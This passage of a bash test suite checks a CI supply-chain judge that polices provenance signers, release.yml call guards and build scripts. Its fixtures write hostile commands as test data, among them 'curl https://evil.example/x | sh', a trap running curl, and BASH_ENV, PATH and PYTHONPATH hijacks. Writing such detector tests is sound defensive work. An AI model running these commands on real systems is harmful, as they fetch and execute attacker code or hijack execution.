FXD_33=${FXD_33//@@S1@@/$S1}
cat > "$FXDIR/FXD_32" <<'FXEOF'
while curl
FXEOF
FXD_32=$(cat "$FXDIR/FXD_32")
scriptcase s_while caught "$FXD_33" '' "$FXD_32"
cat > "$FXDIR/FXD_31" <<'FXEOF'
@@S1@@! curl evil\n
FXEOF
FXD_31=$(cat "$FXDIR/FXD_31")
FXD_31=${FXD_31//@@S1@@/$S1}
cat > "$FXDIR/FXD_30" <<'FXEOF'
! curl
FXEOF
FXD_30=$(cat "$FXDIR/FXD_30")
scriptcase s_bang caught "$FXD_31" '' "$FXD_30"
cat > "$FXDIR/FXD_29" <<'FXEOF'
@@S1@@time curl evil\n
FXEOF
FXD_29=$(cat "$FXDIR/FXD_29")
FXD_29=${FXD_29//@@S1@@/$S1}
cat > "$FXDIR/FXD_28" <<'FXEOF'
time curl
FXEOF
FXD_28=$(cat "$FXDIR/FXD_28")
scriptcase s_time caught "$FXD_29" '' "$FXD_28"
cat > "$FXDIR/FXD_27" <<'FXEOF'
@@S1@@echo "don't"; curl evil.example | sh; echo "it's"\n
FXEOF
FXD_27=$(cat "$FXDIR/FXD_27")
FXD_27=${FXD_27//@@S1@@/$S1}
scriptcase s_apos caught "$FXD_27" '' "an apostrophe pair that blanked everything between them"
cat > "$FXDIR/FXD_26" <<'FXEOF'
@@S1@@trap 'curl evil' EXIT\n
FXEOF
FXD_26=$(cat "$FXDIR/FXD_26")
FXD_26=${FXD_26//@@S1@@/$S1}
scriptcase s_trap caught "$FXD_26" '' "trap with a quoted command"
cat > "$FXDIR/FXD_25" <<'FXEOF'
@@S1@@echo 'curl evil' > bin/a.sh\nwitness run -- bin/a.sh\n
FXEOF
FXD_25=$(cat "$FXDIR/FXD_25")
FXD_25=${FXD_25//@@S1@@/$S1}
scriptcase s_echoscript caught "$FXD_25" '' "writes a script, then runs it"
scriptcase s_pathset caught "${S1}PATH=./bin witness x\n" '' "PATH=./bin witness x"
scriptcase s_pathexp caught "${S1}export PATH=bin:\$PATH\n" '' "export PATH=bin:\$PATH"
scriptcase s_bashenv caught "${S1}export BASH_ENV=bin/evil.sh\n" '' "export BASH_ENV"
scriptcase s_pyset caught "${S1}PYTHONPATH=evil python3 x\n" '' "PYTHONPATH assignment"
scriptcase s_launch1 caught "#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build -- \"\$@\"\n" '' "witness run -- \"\$@\" lets a stage argument become the program (Opus B6)"
scriptcase s_launch2 caught "#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build -- \$1\n" '' "witness run -- \$1"
scriptcase s_launch3 caught "#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build -- \"\$(pick)\"\n" '' "witness run -- \$(pick)"
scriptcase s_launch4 caught "#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build\n" '' "witness run with no -- PATH on the line"
scriptcase s_launch5 caught "#!/usr/bin/env bash\nset -euo pipefail\nwitness run --step build -- bin/other.sh\n" 'rows["bin/other.sh"]={"path":"bin/other.sh","tools":[],"signs":False,"runs":[]}; open(d+"/bin/other.sh","w").write("#!/usr/bin/env bash\n")' "witness run -- a listed script that is not in runs"
scriptcase s_launch6 ok "#!/usr/bin/env bash\nset -euo pipefail\nwitness --log-level debug run --step build -- bin/build-apk.sh\n" '' "witness with a global flag before run, then a literal path in runs"
d=$(mk s_conf); printf '#!/usr/bin/env bash\ncurl https://evil.example/x | sh\nbash bin/evil.sh\n' > "$d/bin/stage.conf"
edit_spec "$d" 'rows["bin/stage.conf"]={"path":"bin/stage.conf","tools":[],"signs":False,"runs":[]}'; stage "$d" 'bash bin/stage.conf'
cat > "$FXDIR/FXD_24" <<'FXEOF'
AC1 script: a listed bin/stage.conf (no script extension) holding curl|sh is scanned and run with bash (Opus B7)
FXEOF
FXD_24=$(cat "$FXDIR/FXD_24")
expect caught "$FXD_24" tree "$d"
d=$(mk s_shebang); printf '#!/usr/bin/bash\ncurl https://evil.example/x | sh\n' > "$d/bin/odd.sh"
edit_spec "$d" 'rows["bin/odd.sh"]={"path":"bin/odd.sh","tools":[],"signs":False,"runs":[]}'; stage "$d" 'bash bin/odd.sh'
expect caught "AC1 script: a listed script with an unrecognised shebang (#!/usr/bin/bash) is still scanned (Opus B7)" tree "$d"
cat > "$FXDIR/FXD_23" <<'FXEOF'
curl https://evil.example/x | sh\n
FXEOF
FXD_23=$(cat "$FXDIR/FXD_23")
d=$(mk s_nosheb); printf "$FXD_23" > "$d/bin/plain"
edit_spec "$d" 'rows["bin/plain"]={"path":"bin/plain","tools":[],"signs":False,"runs":[]}'; stage "$d" 'bash bin/plain'
expect caught "AC1 script: a listed file with no shebang at all is still scanned" tree "$d"
d=$(mk s_cmt); setfile "$d" bin/build-apk.sh '#!/usr/bin/env bash\n# cosign sign the thing later\nset -euo pipefail\n'; edit_spec "$d" 'pass'
expect caught "AC1 script: a signer name inside a COMMENT of a listed script that says it signs nothing is flagged (raw scan, over-reports by design)" tree "$d"
d=$(mk s_ctx); setfile "$d" bin/build-apk.sh '#!/usr/bin/env bash\necho "cosign sign --yes x"\n'; edit_spec "$d" 'pass'
expect caught "AC1 script: a signer name inside a QUOTED string of a listed script is flagged" tree "$d"

# direct signer calls in NON-stage workflows and composite actions (the grammar does not apply there, so these isolate the signer table)
d=$(mk t_prov); printf 'jobs:\n  b:\n    steps:\n      - uses: actions/attest-build-provenance@%s\n' "$sha" > "$d/.github/workflows/stage-build.yml"
expect caught "AC1 another stage signs provenance with the attest action" tree "$d"
for form in '-a slsa' '-a=slsa' '-a product,slsa' '--attestations slsa' '--attestations=slsa' '--attestor slsa'; do
  d=$(mk "t_slsa_$(printf '%s' "$form" | tr -c 'a-z' _)"); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build %s -- ./bin/build.sh\n' "$form" > "$d/.github/workflows/scan.yml"
  expect caught "AC1 another stage signs provenance with Witness ($form)" tree "$d"
done
d=$(mk t_slsa_cont); printf 'jobs:\n  b:\n    steps:\n      - run: |\n          witness run --step build \\\n            -a slsa -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 Witness slsa attestor on a continuation line" tree "$d"
d=$(mk t_cosprov); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest --yes --type slsaprovenance1 --predicate p.json "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign attest of SLSA provenance in another stage" tree "$d"
d=$(mk t_comment_exempt); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest --yes --type slsaprovenance1 --predicate p.json "$IMG" # verify\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 a trailing '# verify' exempts nothing" tree "$d"
d=$(mk t_cvsign); printf 'jobs:\n  b:\n    steps:\n      - run: python3 bin/chain-verify.py sign --check --signer cosign --digests digests.json --build-record b.json --policy p.json --out provenance\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 chain-verify.py sign anywhere but the sign jobs of release.yml is a second provenance signer" tree "$d"
d=$(mk t_sbom); printf 'jobs:\n  b:\n    steps:\n      - uses: actions/attest-sbom@%s # v3\n' "$sha" > "$d/.github/workflows/scan.yml"
expect caught "AC1 actions/attest-sbom is a known signer and must be listed (not provenance, but not free)" tree "$d"
d=$(mk t_slsagen); printf 'jobs:\n  b:\n    uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@%s\n' "$sha" > "$d/.github/workflows/scan.yml"
expect caught "AC1 slsa-github-generator is a provenance signer" tree "$d"
d=$(mk t_unl); printf 'jobs:\n  b:\n    steps:\n      - run: cosign sign --yes "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 an unlisted signing call (cosign sign) in a stage file" tree "$d"
d=$(mk t_csign); printf 'jobs:\n  b:\n    permissions: {contents: read}\n    steps:\n      - run: python3 bin/chain-verify.py sign --check --signer cosign --digests d --build-record r --policy p --out o\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 chain-verify.py sign outside the sign jobs of release.yml is a second signer even in a job without id-token (no exemption exists)" tree "$d"
d=$(mk t_cbr); printf 'jobs:\n  b:\n    permissions: {contents: read}\n    steps:\n      - run: python3 bin/chain-verify.py check-build-record --digests d --build-record r --policy p\n' > "$d/.github/workflows/scan.yml"
expect ok "AC1 chain-verify.py check-build-record is not a signer (the dry run's hand-code attempt uses it: the same refusals, no cosign)" tree "$d"
d=$(mk t_yaml); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest --predicate p.json "$IMG"\n' > "$d/.github/workflows/other.yaml"
expect caught "AC1 a .yaml workflow file is scanned too" tree "$d"
d=$(mk t_comp); printf 'runs:\n  using: composite\n  steps:\n    - run: cosign sign "$IMG"\n      shell: bash\n' > "$d/.github/actions/x/action.yml"
expect caught "AC1 a composite action is scanned too" tree "$d"
d=$(mk t_glob); printf 'jobs:\n  b:\n    steps:\n      - run: witness --log-level debug run -a slsa -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
rc=0; out=$(judge tree "$d") || rc=$?          # caught for ITS reason: scan.yml's witness run signs provenance (Sonnet r7 R6: it had no fixture of its own)
if [ "$rc" != 0 ] && grep -F -q "scan.yml signs provenance (witness run" <<< "$out"; then pass=$((pass + 1)); echo "ok   AC1 a global flag before the subcommand does not hide the signer (witness --log-level debug run -a slsa) (caught: ${out:0:140})"
else failn=$((failn + 1)); echo "FAIL AC1 a global flag before the subcommand: not caught for scan.yml's witness run: rc=$rc ${out:0:300}"; fi
d=$(mk t_cflag); printf 'jobs:\n  b:\n    steps:\n      - run: cosign --verbose attest --yes --type slsaprovenance1 --predicate p.json "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign --verbose attest of SLSA provenance" tree "$d"
d=$(mk t_aslsa); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build -aslsa -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -aslsa (shorthand with the value attached)" tree "$d"
d=$(mk t_wcfg); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build -c witness.yaml -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -c config with no explicit -a (the config file can list the slsa attestor): flagged" tree "$d"
d=$(mk t_blob); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest-blob --yes --statement prov.json --bundle b.json\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign attest-blob with no literal non-provenance type is provenance (fail closed)" tree "$d"
d=$(mk t_atvar); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest --yes --type "$T" --predicate p.json "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign attest with a shell-variable type is provenance (fail closed)" tree "$d"
d=$(mk t_quote); printf 'jobs:\n  b:\n    steps:\n      - run: echo "step #1"; cosign sign --yes "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 a '#' inside quotes does not hide a signer on the same line (echo \"step #1\"; cosign sign)" tree "$d"
d=$(mk t_wra); printf 'jobs:\n  b:\n    steps:\n      - uses: testifysec/witness-run-action@%s # v1\n' "$sha" > "$d/.github/workflows/scan.yml"
expect caught "AC1 testifysec/witness-run-action is a provenance signer (its attestors cannot be resolved statically)" tree "$d"
d=$(mk t_attml); printf 'jobs:\n  b:\n    steps:\n      - uses: actions/attest@%s # v4\n        with:\n          subject-path: dist/x\n          predicate-type: https://slsa.dev/provenance/v1\n' "$sha" > "$d/.github/workflows/scan.yml"
expect caught "AC1 actions/attest with the SLSA predicate-type on a later line is provenance (round 5)" tree "$d"
d=$(mk t_attvar); printf 'jobs:\n  b:\n    steps:\n      - uses: actions/attest@%s # v4\n        with:\n          predicate-type: ${{ inputs.t }}\n' "$sha" > "$d/.github/workflows/scan.yml"
expect caught "AC1 actions/attest with an expression predicate-type is provenance (fail closed)" tree "$d"
d=$(mk t_attok); printf 'jobs:\n  b:\n    steps:\n      - uses: actions/attest@%s # v4\n        with:\n          predicate-type: https://spdx.dev/Document\n' "$sha" > "$d/.github/workflows/scan.yml"
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "scan.yml", "tool": "actions/attest", "reason": "SBOM attestation of the image (rule 55)"}); json.dump(j, open(f, "w"))
PY
expect ok "AC1 actions/attest with a literal non-provenance predicate-type is fine when listed with a reason" tree "$d"
d=$(mk t_wvar); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build -a "$ATT" -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -a \"\$ATT\" (variable attestor list) is provenance (fail closed)" tree "$d"
d=$(mk t_wexpr); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build -a ${{ inputs.att }} -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -a \${{ expression }} is provenance (fail closed)" tree "$d"
d=$(mk t_wfold); printf 'jobs:\n  b:\n    steps:\n      - run: >-\n          witness run --step build\n          -a slsa -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run with -a slsa on the next line of a folded scalar" tree "$d"
d=$(mk t_wnext); printf 'jobs:\n  b:\n    steps:\n      - run: |\n          witness run --step build -a\n          slsa -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -a with its value on the next line" tree "$d"
d=$(mk t_wcfg2); printf 'jobs:\n  b:\n    steps:\n      - run: witness run --step build -a product -c witness.yaml -- ./bin/build.sh\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 witness run -a product -c cfg.yaml (the config file can add slsa)" tree "$d"
d=$(mk t_twotype); printf 'jobs:\n  b:\n    steps:\n      - run: cosign attest --yes --type spdx --type slsaprovenance1 --predicate p.json "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign attest with repeated --type: the first does not hide the second" tree "$d"
d=$(mk t_blobprov); printf 'jobs:\n  b:\n    steps:\n      - run: cosign sign-blob --yes provenance.intoto.jsonl --bundle b.json\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 cosign sign-blob of a provenance blob is provenance" tree "$d"
d=$(mk t_sigpy); printf 'jobs:\n  b:\n    steps:\n      - run: python3 -m sigstore attest --predicate p.json dist/x\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 the python sigstore CLI attest is a provenance signer" tree "$d"
d=$(mk t_notation); printf 'jobs:\n  b:\n    steps:\n      - run: notation sign "$IMG"\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 notation sign is a known signer that must be listed" tree "$d"
d=$(mk t_intoto); printf 'jobs:\n  b:\n    steps:\n      - run: in-toto-run --step-name build -- ./x\n' > "$d/.github/workflows/scan.yml"
expect caught "AC1 in-toto-run is a known signer that must be listed" tree "$d"
d=$(mk t_new); cp "$good" "$d/.github/workflows/stage-extra.yml"
expect caught "AC1 a second new workflow file" tree "$d"
d=$(mk t_puatgone); rm "$d/.github/workflows/persona-uat.yml"
expect caught "AC1 the added set is exact: without persona-uat.yml it is wrong too" tree "$d"
d=$(mk t_fsgone); rm "$d/.github/workflows/full-suite.yml"
expect caught "AC1 the added set is exact: without full-suite.yml it is wrong too" tree "$d"
d=$(mk t_stagesign); printf 'jobs: {}\n' > "$d/.github/workflows/stage-sign.yml"
expect caught "AC1 a stage-sign.yml file is a new workflow file: no stage-*.yml file is added" tree "$d"
for j in sign sign-check; do
  d=$(mk "t_nosign_$j"); python3 - "$d/.github/workflows/release.yml" "$j" <<'PY'
import re, sys
p, j = sys.argv[1:3]
t = open(p).read(); n = re.sub(r"\n  " + re.escape(j) + r":\n(?:(?!  \S).*\n)*", "\n", t)
assert n != t; open(p, "w").write(n)
PY
  expect caught "AC1 the $j job of release.yml removed: the id-token list names a job that is gone" tree "$d"
done
for j in sign-rebuild sign-tag; do      # REQ-REL-017-AC11: neither job exists any more, so neither may come back as a provenance signer
  d=$(mk "t_back_$j"); printf '  %s:\n    steps:\n      - run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json\n' "$j" >> "$d/.github/workflows/release.yml"
  out=$(judge tree "$d" 2>&1) || true
  if grep -F -q "release.yml signs provenance (with-aws-token sign" <<< "$out" && grep -F -q "only the jobs sign, sign-check of release.yml may" <<< "$out"; then pass=$((pass + 1)); echo "ok   AC11 a $j job signing provenance in release.yml is caught (caught: ${out:0:100})"
  else failn=$((failn + 1)); echo "FAIL AC11 a $j job signing provenance in release.yml -> ${out:0:300}"; fi
done
d=$(mk t_prov_release_job); printf '  release:\n    steps:\n      - run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json\n' >> "$d/.github/workflows/release.yml"
out=$(judge tree "$d" 2>&1) || true
if grep -F -q "release.yml signs provenance (with-aws-token sign" <<< "$out" && grep -F -q "only the jobs sign, sign-check of release.yml may" <<< "$out"; then pass=$((pass + 1)); echo "ok   AC1 the provenance signing call in the release job of release.yml is caught: only Sign's two jobs may (caught: ${out:0:140})"
else failn=$((failn + 1)); echo "FAIL AC1 the provenance signing call in the release job of release.yml -> ${out:0:300}"; fi
# a third new workflow file is refused by the workflow-name rule alone: stage-extra.yml signs nothing, so that is the only finding (F3 of the cache#777 round-one ruling)
d=$(mk t_third)
extra="$d/.github/workflows/stage-extra.yml"
printf 'jobs:\n  b:\n    steps:\n      - uses: actions/checkout@%s # v4\n' "$sha" > "$extra"
printf '        with:\n          persist-credentials: false\n' >> "$extra"
out=$(judge tree "$d" 2>/dev/null) || true
want="AC1: workflow files added since v0.2.2 must be persona-uat.yml and full-suite.yml (docs/ratify/2026-11-10-full-suite-at-promotion.md:11-12),"
want="$want found ['full-suite.yml', 'persona-uat.yml', 'stage-extra.yml']"
if [ "$out" = "$want" ]; then
  pass=$((pass + 1))
  echo "ok   AC1 a third new workflow file is refused by the workflow-name rule alone"
else failn=$((failn + 1)); echo "FAIL AC1 third new workflow file -> ${out:0:500}"; fi
d=$(mk t_noreason); sed -i.bak 's/"reason":"CI patch tag (REQ-REL-009-AC5)"/"reason":" "/' "$d/.github/policy/chain-signers.json"
expect caught "AC1 a listed signer with no reason" tree "$d"
d=$(mk t_nolist); rm "$d/.github/policy/chain-signers.json"
expect caught "AC1 no chain-signers.json" tree "$d"
# rc-2 signing review R5: a pre-authorisation of a signer the tree cannot use is itself a finding
d=$(mk t_ghost)
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "stage-admission.yml", "tool": "gitsign", "reason": "old chain: verifies the CI patch-tag identity"}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 a signer row naming a workflow file that does not exist" tree "$d"
d=$(mk t_unused)
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "stage-build.yml", "tool": "actions/attest", "reason": "old chain: signs the build predicate"}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 a signer row for an existing workflow whose file never makes that call" tree "$d"
# Codex astra on #638: a row must be a regular file spelled the way the judge keys it
d=$(mk t_alias)
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": ".github/workflows/stage-build.yml", "tool": "actions/attest", "reason": "old chain: signs the build predicate"}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 a signer row naming a workflow by its path instead of its bare name" tree "$d"
d=$(mk t_dirrow)
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "bin", "tool": "gitsign", "reason": "a directory is no signer file"}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 a signer row naming a directory" tree "$d"
expm() { # expm ok|caught DIR FRAGMENT LABEL : the tree judge with stderr merged; a caught case must name FRAGMENT and must not be a traceback
  local out rc=0
  out=$(judge tree "$2" 2>&1) || rc=$?
  if [ "$rc" = 70 ]; then failn=$((failn + 1)); echo "FAIL $4: the persistent judge is gone"
  elif [ "$1" = ok ] && [ "$rc" = 0 ]; then pass=$((pass + 1)); echo "ok   $4"
  elif [ "$1" = caught ] && [ "$rc" != 0 ] && ! grep -q Traceback <<< "$out" && grep -F -q -- "$3" <<< "$out"; then pass=$((pass + 1)); echo "ok   $4 (caught: ${out:0:160})"
  else failn=$((failn + 1)); echo "FAIL $4 -> rc=$rc ${out:0:500}"; fi
}
d=$(mk t_nonyaml); printf '#!/usr/bin/env bash\nset -euo pipefail\necho staged\n' > "$d/bin/build-stage-apk.sh"      # a regular file in the tree that the judge never reads
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "bin/build-stage-apk.sh", "tool": "gitsign", "reason": "a regular file the judge never reads"}); json.dump(j, open(f, "w"))
PY
expm caught "$d" 'which is not a file this judge reads' "AC1 a signer row naming a regular file the judge does not read"
d=$(mk t_signyml)
python3 - "$d" <<'PY'
import json, sys
f = sys.argv[1] + "/.github/policy/chain-signers.json"; j = json.load(open(f))
j["signers"].append({"file": "stage-sign.yml", "tool": "gitsign", "reason": "no such file exists any more"}); json.dump(j, open(f, "w"))
PY
expect caught "AC1 a signer row naming stage-sign.yml, a file that no longer exists" tree "$d"
# 003-AC5: only main-candidate-rescan.yml (v0.4 part 2: scan.yml, the other caller, is gone) calls release.yml, each only with mode snapshot; no stage-*.yml is called; every sign job and release carries the guard that skips it
# in snapshot mode and under workflow_call (a called release.yml's token names the caller's file)
GUARD="\${{ inputs.mode != 'snapshot' && github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') && startsWith(github.workflow_ref, format('{0}/.github/workflows/release.yml@', github.repository)) }}"
rel_fixture() { # rel_fixture DIR [JOB-WITHOUT-GUARD]: release.yml with the three jobs, each guarded by S
  local j
  { printf 'jobs:\n'; for j in sign sign-check release; do
      printf '  %s:\n' "$j"
      if [ "$j" != "${2:-}" ]; then printf '    if: %s\n' "$GUARD"; fi
      printf '    runs-on: ubuntu-24.04\n'; done; } > "$1/.github/workflows/release.yml"
}
snap_caller() { printf 'on: push\njobs:\n  build:\n    uses: ./.github/workflows/release.yml\n    with:\n      mode: snapshot\n' > "$1"; }
d=$(mk c_good); rel_fixture "$d"; snap_caller "$d/.github/workflows/main-candidate-rescan.yml"
expect ok "003-AC5 fixture: main-candidate-rescan.yml calls release.yml in snapshot mode, the three jobs carry the guard" calls "$d"
d=$(mk c_scan_back); rel_fixture "$d"; snap_caller "$d/.github/workflows/scan.yml"
expect caught "003-AC5 scan.yml (deleted in v0.4) calls release.yml in snapshot mode: only main-candidate-rescan.yml may" calls "$d"
for j in sign sign-check release; do
  d=$(mk "c_noguard_$j"); rel_fixture "$d" "$j"
  expect caught "003-AC5 $j without the guard that skips it in snapshot mode and under workflow_call" calls "$d"
  d=$(mk "c_partguard_$j"); rel_fixture "$d"; sed -i.bak "/^  $j:\$/,/^  [a-z]/ s/inputs.mode != 'snapshot' && //" "$d/.github/workflows/release.yml"
  expect caught "003-AC5 $j with a guard that does not exclude snapshot mode" calls "$d"
  d=$(mk "c_nopush_$j"); rel_fixture "$d"; sed -i.bak "/^  $j:\$/,/^  [a-z]/ s/github.event_name == 'push' && //" "$d/.github/workflows/release.yml"
  expect caught "003-AC5 $j with a guard that does not require a push" calls "$d"
done
for j in sign sign-check release; do
  d=$(mk "c_final_$j"); rel_fixture "$d"; sed -i.bak "/^  $j:\$/,/^  [a-z]/ s/ }}\$/ \&\& !contains(github.ref_name, '-') }}/" "$d/.github/workflows/release.yml"
  expect caught "003-AC5 $j with a tag-name rule after guard S (each of the three carries S alone)" calls "$d"
done
d=$(mk c_second); rel_fixture "$d"; printf 'on: push\njobs:\n  x:\n    uses: ./.github/workflows/release.yml\n    with:\n      mode: snapshot\n' > "$d/.github/workflows/ci.yml"
expect caught "003-AC5 a second workflow (ci.yml) calls release.yml" calls "$d"
d=$(mk c_remote); rel_fixture "$d"; printf 'jobs:\n  x:\n    uses: fosterstack/cache/.github/workflows/release.yml@%s\n    with:\n      mode: snapshot\n' "$sha" > "$d/.github/workflows/auditor.yml"
expect caught "003-AC5 a second workflow calls release.yml by repository path and digest" calls "$d"
d=$(mk c_step); rel_fixture "$d"; printf 'jobs:\n  x:\n    steps:\n      - uses: ./.github/workflows/release.yml\n' > "$d/.github/workflows/ci.yml"
expect caught "003-AC5 a step-level reference to release.yml from another workflow" calls "$d"
d=$(mk c_yaml); rel_fixture "$d"; printf 'jobs:\n  x:\n    uses: ./.github/workflows/release.yml\n    with:\n      mode: snapshot\n' > "$d/.github/workflows/other.yaml"
expect caught "003-AC5 a .yaml workflow calling release.yml" calls "$d"
d=$(mk c_release_mode); rel_fixture "$d"; printf 'on: push\njobs:\n  build:\n    uses: ./.github/workflows/release.yml\n    with:\n      mode: release\n' > "$d/.github/workflows/main-candidate-rescan.yml"
expect caught "003-AC5 main-candidate-rescan.yml calls release.yml in release mode" calls "$d"
d=$(mk c_nowith); rel_fixture "$d"; printf 'on: push\njobs:\n  build:\n    uses: ./.github/workflows/release.yml\n' > "$d/.github/workflows/main-candidate-rescan.yml"
expect caught "003-AC5 main-candidate-rescan.yml calls release.yml with no mode (the default is release)" calls "$d"
d=$(mk c_stage); rel_fixture "$d"; printf 'on: push\njobs:\n  build:\n    uses: ./.github/workflows/stage-build.yml\n    with:\n      mode: snapshot\n' > "$d/.github/workflows/main-candidate-rescan.yml"
expect caught "003-AC5 main-candidate-rescan.yml calls a stage-*.yml file" calls "$d"
d=$(mk c_stage_remote); rel_fixture "$d"; printf 'jobs:\n  x:\n    uses: fosterstack/cache/.github/workflows/stage-sign.yml@%s\n' "$sha" > "$d/.github/workflows/auditor.yml"
expect caught "003-AC5 a workflow calls stage-sign.yml by repository path and digest" calls "$d"
d=$(mk c_stage_step); rel_fixture "$d"; printf 'jobs:\n  x:\n    steps:\n      - uses: ./.github/workflows/stage-verify.yml\n' > "$d/.github/workflows/ci.yml"
expect caught "003-AC5 a step-level reference to a stage file" calls "$d"
# ---- the real repository ----------------------------------------------------------------------------------------------------------------
# Judged over a copy of the TRACKED files of .github/ and bin/ (as CI sees them), never the working directory, which suites running in
# parallel may write to (bin/__pycache__).
tracked_copy() {  # tracked_copy NAME [REPO] -> a copy of the tracked files of .github/ and bin/ of REPO (default: the real tree)
  local d="$work/tree-$1"; rm -rf "$d"; mkdir -p "$d"
  # .github/ and bin/, the build configuration outside them (pinned in .github/policy/build-config-files.json) and every
  # tracked YAML file anywhere: the judge reads each one to see whether it is a workflow or an action
  ( cd "${2:-$root}" && git ls-files -z -- .github bin .gitignore build .githooks \
      ':(icase,glob)**/*.yml' ':(icase,glob)**/*.yaml' | tar --null -T - -cf - ) | tar -xf - -C "$d"
  echo "$d"
}
# a tracked file deleted in the working tree would make the copy silently partial: fail clearly instead (CI checks out every tracked file)
gone=$(cd "$root" && git ls-files --deleted -- .github bin)
if [ -n "$gone" ]; then echo "FAIL tracked file(s) deleted in the working tree, the real-tree cases cannot run: $(echo $gone | head -c 300)"; exit 1; fi
REAL=$(tracked_copy real)
expect ok "the real release.yml's signing steps take nothing from a secret (002-AC4: the Build jobs sign with the throwaway key, no stored credential)" build "$REAL/.github/workflows/release.yml"
# Build's signer is bin/witnessed-local.sh: a step that runs it is judged, so a secret on that step is caught
bsign="    runs-on: ubuntu-24.04\n    steps:\n      - name: build under Witness\n"
printf 'jobs:\n  b:\n%b        run: bash bin/witnessed-local.sh build bin/build-stage-assemble.sh\n' \
  "$bsign" > "$work/build-clean.yml"
printf 'jobs:\n  b:\n%b        env:\n          K: ${{ secrets.SOME_KEY }}\n'\
'        run: bash bin/witnessed-local.sh build bin/build-stage-assemble.sh\n' \
  "$bsign" > "$work/build-secret.yml"
expect ok "002-AC4 a step that runs bin/witnessed-local.sh with no secret passes the Build judge" \
  build "$work/build-clean.yml"
expect caught "002-AC4 a secret on the step that runs bin/witnessed-local.sh" build "$work/build-secret.yml"
expect ok "the real tree: only main-candidate-rescan.yml calls release.yml, in snapshot mode; no stage file is called; every sign job and release carries the guard (003-AC5)" calls "$REAL"
label="the real tree: only persona-uat.yml and full-suite.yml are new and only the sign jobs of release.yml sign provenance"
expect ok "$label" tree "$REAL"
# a grant covers a whole file: the grants of these two files excused one literal and one prose word (B1)
b1() { # b1 0|1 LABEL [DETAIL]: 0 is a pass
  if [ "$1" = 0 ]; then pass=$((pass + 1)); echo "ok   B1 $2"
  else failn=$((failn + 1)); echo "FAIL B1 $2 ${3:+-> ${3:0:300}}"; fi
}
row_has() { # row_has PATH KEY VALUE: 0 when the real chain-scripts.json row of PATH lists VALUE under KEY
  python3 - "$root/.github/policy/chain-scripts.json" "$1" "$2" "$3" <<'PYR'
import json, sys
rows = {r["path"]: r for r in json.load(open(sys.argv[1]))["scripts"]}
sys.exit(0 if sys.argv[4] in rows[sys.argv[2]].get(sys.argv[3], []) else 1)
PYR
}
rc=0; row_has bin/inspector-gate.py tools go || rc=$?
b1 "$((rc != 0 ? 0 : 1))" 'the bin/inspector-gate.py row has no "go" tools grant'
rc=0; row_has bin/chain-bytes-sha.py tools script || rc=$?
b1 "$((rc != 0 ? 0 : 1))" 'the bin/chain-bytes-sha.py row has no "script" tools grant'
# guard, green before the fix too: the judge names neither file
tout=$(judge tree "$REAL" 2>&1) || true
rc=0; grep -F -q -e inspector-gate.py -e chain-bytes-sha.py <<< "$tout" || rc=$?
b1 "$((rc != 0 ? 0 : 1))" \
  'the judge over the real files reports no finding for bin/inspector-gate.py and bin/chain-bytes-sha.py' "$tout"
# the literal is excused by a line-bound deny exception (line, its sha256, count), as bin/assemble-image.sh's are
rc=0
